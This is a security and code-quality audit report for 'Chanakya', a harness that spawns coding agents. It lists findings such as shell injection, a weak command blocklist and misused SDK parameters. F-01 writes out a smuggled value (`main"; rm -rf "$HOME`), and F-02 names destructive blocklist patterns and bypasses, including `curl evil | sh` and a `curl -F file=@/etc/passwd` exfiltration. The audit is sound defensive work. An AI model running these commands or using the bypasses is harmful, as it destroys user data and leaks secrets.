# Chanakya Code Audit — 2026-04-29

Branch: `claude/code-audit-Wmow8` · Version: 0.6.0 · Source files: 106 · Test files: 87

## Executive summary

| Severity | Count |
|----------|-------|
| High     | 6     |
| Medium   | 6     |
| Low      | 7     |

**Top 3 to fix this week**

1. **F-01** — Shell injection via `baseBranch` in `Sandbox.create`
   (`src/runtime/sandbox.ts:19`).
2. **F-05** — `askExpert` invokes CLI flags that don't exist
   (`src/agents/router-expert.ts:44-50`); the entire expert-router code path
   is dead.
3. **F-06** — `judge.ts` calls `client.messages.create` with non-existent SDK
   parameters (`cache_control`, `output_config`); `chanakya analysis --judge`
   throws on first use (`src/observability/analysis/judge.ts:89-98`).

## Threat model

Chanakya **trusts the coding agents it spawns**. Agents have a `run_command`
MCP tool that can execute arbitrary shell, plus `write_file` scoped only to
the sandbox worktree. Defense at the harness boundary cannot make
agent-supplied commands safe — the security goal is that the harness itself
doesn't *amplify* what an agent can already do (e.g. by introducing shell
injection from harness inputs, or by writing to paths outside the sandbox on
the host).

`~/.chanakya/` is treated as fully trusted. A user who can write to
`~/.chanakya/agents.d/*.json` already has shell access; we don't try to
defend against that.

## Findings

### High severity

#### F-01 — Shell injection via `baseBranch` in `Sandbox.create`

- **Location:** `src/runtime/sandbox.ts:19`
- **Reachable from:** CLI (no flag yet, defaults to `'main'`),
  `RunCoordinator.execute({ baseBranch })`,
  `ChanakayaStdioServer._startRun` MCP tool input
  (`src/runtime/chanakaya-stdio-server.ts:69`),
  `RunCoordinator.initialize({ baseBranch })`.
- **Issue:** `execSync(\`git worktree add "${root}" -b "${branch}" "${baseBranch}"\`, ...)`.
  `runId`/`taskId` are UUIDs (safe), but `baseBranch` is forwarded unmodified
  from CLI/MCP input. A value like `main"; rm -rf "$HOME` runs as host shell.
- **Impact:** Arbitrary host-side command execution from any client that can
  reach the chanakya MCP server (currently stdio-only) or set the option.
- **Fix:** Use `execFileSync('git', ['worktree', 'add', root, '-b', branch, baseBranch])`
  — the same pattern this class already uses at lines 43, 53, 62. Migrate the
  remaining `execSync` callsites (lines 80, 100, 115) for consistency; their
  inputs are UUID-derived and safer in practice but they should not stand out
  as the only string-interpolated shell calls.

#### F-02 — `run_command` blocklist gives a false sense of security

- **Location:** `src/tools/run-command.ts:4`
- **Issue:** Five regexes (`rm -rf /`, fork-bomb, `mkfs`, `dd if=`, `> /dev/sd`)
  miss obvious variants (`rm -rf ~`, `rm  -rf  /` with extra spaces,
  `bash -c 'rm -rf /'`, `curl evil | sh`, exfiltration via `curl -F file=@/etc/passwd`).
  `cwd: ctx.sandboxRoot` does not contain the agent — absolute paths and
  `cd ..` work fine.
- **Impact:** Reviewers/operators may believe the harness restricts agent
  shell access when it does not.
- **Fix:** Either delete the blocklist and document that `run_command` is
  unrestricted, or move execution into a real sandbox (firejail / bwrap /
  container / seccomp profile). Half-measures are worse than no-measures.

#### F-03 — Drop-in JSON loaded as command source

- **Locations:** `src/agents/registry.ts:180-194`, `src/agents/quota.ts:55`,
  `src/agents/list.ts:37`, `src/agents/select.ts:58`
- **Issue:** `~/.chanakya/agents.d/*.json` contributes `checkAvailable` and
  `quotaCheckCmd` strings that are later passed to `exec(cmd, ...)` (shell-mode).
  Drop-in entries override built-in catalog entries by name
  (`registry.ts:210`).
- **Impact:** Anyone able to write `~/.chanakya/agents.d/` can run arbitrary
  shell on every subsequent `chanakya` command. As noted in the threat model,
  this user already has shell access — but the file is loaded silently with
  no schema validation, which is fragile beyond just the security angle.
- **Fix:** Validate drop-in JSON against a zod schema (the project already
  depends on zod). Reject `checkAvailable` / `quotaCheckCmd` unless they
  match a `^\w[\w\s\-/."'|@:]*$` allowlist, or split them into
  `{ cmd: string, args: string[] }` shape so `execFile` can be used.

#### F-04 — Stderr/stdout buffers in `Harness.run` are unbounded

- **Location:** `src/runtime/harness.ts:65-74`
- **Issue:** `errChunks: Buffer[]` and `outChunks: Buffer[]` accumulate every
  chunk from a 5-minute (default) sub-agent process. Tens of MB per task is
  typical for chatty agents (`gemini --yolo`, opencode `--format json`);
  hundreds of MB is reachable in pathological cases (sustained ≥300 KB/s of
  stdout). The full buffer is only used for tail truncation
  (`harness.ts:130,174`) and the final-line token-parser
  (`harness.ts:89,99`).
- **Impact:** Memory pressure under DAG runs with many parallel sub-agents;
  OOM possible at the pathological end.
- **Fix:** Replace `Buffer[]` with a rolling buffer that retains only the
  last ~1 MB. `parseClaudeTokens` only needs the final `result` event line,
  which is the tail; `parseOpencodeTokens` returns zeros today (see F-13).

#### F-05 — `askExpert` calls non-existent CLI flags

- **Location:** `src/agents/router-expert.ts:44-50`
- **Issue:** Builds `chanakya run --skill model-router --timeout-ms <n>`,
  but `src/cli/index.ts:48-100` registers neither `--skill` nor
  `--timeout-ms`. Commander rejects with "unknown option"; caller swallows
  the error in a bare `} catch { /* try next */ }` (line 57) and falls
  through to deterministic fallback.
- **Impact:** The expert-router feature documented in
  `skills/model-router.md` and `src/agents/scorers/types.ts` is dead code in
  production. No telemetry, no warning — the only signal is that
  `Decision.source` is always `'deterministic-fallback'`.
- **Fix:** Either implement the missing flags (and a non-recursive run path
  for the model-router skill) or delete the expert-router integration and
  the `expertRouter` config block.

#### F-06 — `judge.ts` uses non-existent Anthropic SDK parameters

- **Location:** `src/observability/analysis/judge.ts:89-98`
- **Issue:** Passes top-level `cache_control: { type: 'ephemeral' }` and
  `output_config: { format: { type: 'json_schema', schema: VERDICT_SCHEMA } }`
  to `client.messages.create`. Neither is a valid `MessageCreateParams`
  field. `cache_control` belongs on individual content blocks
  (system/messages); structured output requires a tool definition with
  `input_schema`, not a top-level `output_config`.
- **Impact:** `chanakya analysis <runId> --judge` throws
  "unrecognized parameter" on every invocation; verdict columns never
  populate (`run_reviews.judge_*` stays NULL).
- **Fix:** Move `cache_control` to the system block:
  `system: [{ type: 'text', text: SYSTEM_PROMPT, cache_control: { type: 'ephemeral' } }]`.
  Replace `output_config` with a single tool whose `input_schema` is
  `VERDICT_SCHEMA`, set `tool_choice: { type: 'tool', name: 'verdict' }`,
  and read `response.content[0].input` instead of parsing `text`. Update
  default model id to a real Anthropic model id (`claude-haiku-4-5-20251001`
  matches the catalog at `src/agents/catalog.ts:50`).

### Medium severity

#### F-07 — DAG re-spawn drops the original task's `agent` selection

- **Location:** `src/coordinator/run-coordinator.ts:392`
- **Issue:** `_handleTaskComplete` calls `this._spawnTask(t, 'auto')` for
  every newly-ready downstream task, ignoring `t.spec.agent`. The
  `resume()` path on line 292 correctly uses `node.spec.agent ?? 'auto'`,
  and the root-task call on line 229 passes the explicit `agentType`. This
  is the only inconsistent spawn site.
- **Impact:** A DAG that pins `agent: 'claude-code'` on a downstream task
  will instead re-run the auto-selector after its parents finish; users
  can't reliably target a specific agent for non-root tasks via TaskSpec.
- **Fix:** `this._spawnTask(t, t.spec.agent ?? 'auto', t.spec.model)`.

#### F-08 — Phoenix tailer re-exports incomplete spans

- **Location:** `src/observability/phoenix/tailer.ts:131-150,200-220`
- **Issue:** `processFile` runs on every `fs.watch` change event with no
  terminal-event gate. The `processedFiles` debounce keys on
  `${file}:${mtime}` (line 209) — every JSONL append bumps mtime, so the
  debounce never matches. A run that emits 50 events generates 50 partial
  AGENT spans in Phoenix, each with the same trace id (deterministic
  `makeId` at `eventToSpan.ts:132`) but progressively more children.
- **Impact:** Phoenix UI shows duplicated/partial traces; storage and
  network amplification.
- **Fix:** Either skip export until a terminal event is seen
  (`run:finished`/`run:failed`/`run_complete` with `status: 'success'`) and
  one final flush, or commit to a streaming model and document that runs
  are visible incrementally. Either way, fix the debounce key — it should
  hash a recent prefix of the file or the last-seen size, not mtime.

#### F-09 — `Session.events()` re-parses entire JSONL per poll

- **Location:** `src/runtime/session.ts:141-162`, called from
  `isComplete()` at line 117, which is polled every 500 ms by
  `Harness._waitForSignal` (`harness.ts:13,219-221`).
- **Issue:** Every poll reads the whole `.chanakya/events/<runId>.jsonl`,
  splits, and JSON.parses every line. For a 10-minute run with 1k events,
  that's 1 200 polls × 1k events ≈ 1.2M `JSON.parse` calls and tens to
  low-hundreds of MB of cumulative allocations spread across the run, just
  to detect completion. The shape is O(polls × events).
- **Impact:** Silent CPU/IO load proportional to run length squared.
  Aggravates F-04 because the same buffer is re-read by Session and the
  in-memory chunk arrays at the same time.
- **Fix:** Cache `task_complete` detection on `Session` — set `_complete`
  in `append('task_complete', ...)` directly, and only re-read the file in
  `isComplete()` for cross-process completions (subagent-mcp-stdio writes
  to JSONL from a child process). Or query SQLite by `thread_id` and
  `type='task_complete'` — that's an indexed lookup, not a file scan.

#### F-10 — `freePort()` race window

- **Location:** `src/runtime/mcp-server.ts:154-163`
- **Issue:** Opens a server on port 0, reads the assigned port, closes the
  server, then a separate `listen(port)` re-binds it. Between close and
  re-listen another process can grab the same port.
- **Impact:** Sub-agents fail to connect to the harness MCP server when
  ports are tight (CI runners, Codespaces).
- **Fix:** Pass `0` to `_httpServer.listen(0, '127.0.0.1', ...)` directly
  and read `address().port` after listen succeeds. The intermediate `freePort()`
  helper isn't needed.

#### F-11 — Atomic-write missing for cached JSON files

- **Locations:** `src/agents/decision-cache.ts:60-70,94-98`,
  `src/agents/quota.ts:27-30`,
  `src/agents/models-cache.ts:51-58`
- **Issue:** Plain `fs.writeFile`. Concurrent `chanakya run` invocations
  (or a Ctrl-C mid-write) can leave a half-written file that subsequent
  loads crash on (`JSON.parse` throws). `loadDecisions` swallows it (catch
  → `{}`), so decision cache silently resets, but
  `loadQuotaCache`/`readCache` propagate the error.
- **Impact:** Spurious failures and silently dropped caches under
  concurrency.
- **Fix:** Write to `<path>.tmp` then `fs.rename(<path>.tmp, <path>)`.
  Atomicity on POSIX is sufficient here; full multi-writer locking is
  overkill given the workload.

#### F-12 — Sandbox cleanup leaks branch refs on partial failure

- **Location:** `src/runtime/sandbox.ts:99-120`
- **Issue:** When `git worktree remove --force` fails, `fs.rmSync` deletes
  the directory, but the worktree registration in `.git/worktrees/` and
  the branch ref both remain. The branch-delete on line 115 is gated on
  the earlier `git worktree list --porcelain` parse — if that fails, the
  branch ref leaks.
- **Impact:** `chanakya/<runId>/<taskId>` branches accumulate over time;
  re-running the same `(runId, taskId)` (rare in production but common in
  tests) hits "branch already exists".
- **Fix:** Always run `git worktree prune` after `rmSync` to clear stale
  registrations, and always attempt `git branch -D` (tolerate failure)
  using the branch we constructed at create-time rather than re-deriving
  it from `git worktree list`. Sandbox already stores `this.branch`.

### Low severity

#### F-13 — `parseOpencodeTokens` returns zeros

- **Location:** `src/runtime/token-parser.ts:87-89`
- **Issue:** Documented gap. Opencode's `--format json` emits NDJSON; token
  schema unverified, so the parser is a stub.
- **Impact:** Opencode runs show 0 tokens in `chanakya status` and
  `chanakya tokens`, distorting cost roll-ups.
- **Fix:** Confirm opencode emits a final `assistant` or `result` event
  with usage, and parse it. Until then, log a one-time warning so
  operators know costs are missing rather than silently seeing $0.

#### F-14 — `getDb()` runs ALTER on every cold open

- **Location:** `src/memory/sqlite.ts:27-44`
- **Issue:** Three `PRAGMA table_info` reads + conditional ALTERs on every
  cold open; no migration version table. Cheap today but accumulates.
- **Fix:** Introduce a `_meta` table with `version INTEGER` and run
  numbered migrations until version matches. Don't add this until a
  fourth migration lands — current pattern is fine for three.

#### F-15 — `drift-canary` mis-counts duplicate completions

- **Location:** `src/runtime/drift-canary.ts:21-26`
- **Issue:** Counts every `task_complete` event in the JSONL. A task that
  emits `task_complete` then `task_failed` (or two `task_complete`s via
  re-spawn) inflates `jsonlCount` past `sqlCount` and triggers a spurious
  warn.
- **Fix:** Track distinct `taskId`s with `task_complete` instead of raw
  count.

#### F-16 — `spawn_reviewer` parses JSON from a free-form summary

- **Location:** `src/runtime/chanakaya-stdio-server.ts:144-166`
- **Issue:** `result.summary` is the agent's natural-language `task_complete`
  payload; agents do not reliably emit valid JSON. The parse fallback
  treats the whole summary as a single comment, losing structure.
- **Fix:** Define a structured field on `task_complete` for reviewer
  verdicts (`{ approved: boolean, comments: string[] }`) and document it
  in the reviewer skill prompt. Or call the reviewer as a tool with
  `input_schema` rather than relying on summary parsing.

#### F-17 — `(agent as any).model` leaks blank model into telemetry

- **Location:** `src/core/dispatch-one-task.ts:123`
- **Issue:** `CodingAgent` interface has no `model` field, so the cast
  reads `undefined` for any agent class that doesn't expose `model`
  publicly. The fallback `?? ''` produces a blank `model` in the
  `decisionChain` and the `task:decision` event payload.
- **Fix:** Add `readonly model: string` to `CodingAgent`
  (`src/agents/index.ts:3-23`); each agent already stores it on the
  constructor and just needs to mark it `public readonly`. Drop the cast.

#### F-18 — `as any` casts on validated CLI flags

- **Location:** `src/cli/index.ts:78,83,96,97`
- **Issue:** Casts after the validation checks already narrowed the value.
- **Fix:** Replace with a typed `parseEnum<T>(values, name)` helper that
  returns `T | never`. Mechanical change, low value.

#### F-19 — MCP body limit may be too low for `write_file` (preventive)

- **Location:** `src/runtime/mcp-server.ts:134`
- **Issue:** 1 MB cap on POST body. No evidence any current agent has hit
  it, but agents writing a large fixture or generated SQL dump would 413.
  Flagged as preventive, not corrective.
- **Fix:** Bump to 16 MB, or expose `CHANAKYA_MCP_MAX_BODY` env var.

### Build / hygiene

Confirm the release script (`prepublishOnly`) uses `npm ci` rather than
`npm install` so lockfile drift can't ship — `package.json` currently
reads `prepublishOnly: npm run build && npm test`, with no explicit
install step.

## Out of scope

- Agent CLI behavior (gemini, claude, ag, opencode) — chanakya doesn't
  control these.
- Phoenix server itself.
- Skills/* prompt content — not code.
- Tests under `tests/` — not audited.

## Re-audit checklist

Files most worth re-auditing as the project grows:

1. `src/runtime/sandbox.ts` — boundary between harness and host shell.
2. `src/tools/run-command.ts`, `src/tools/{read,write}-file.ts` — agent
   capabilities.
3. `src/agents/select.ts` and `src/agents/scorers/*` — selection correctness
   directly affects cost.
4. `src/observability/analysis/judge.ts` — Anthropic SDK API changes; verify
   each release.
5. `src/runtime/chanakaya-stdio-server.ts` — MCP surface attackable from any
   MCP client.
6. `src/coordinator/run-coordinator.ts` — DAG correctness; the
   re-spawn/resume code paths diverge easily.
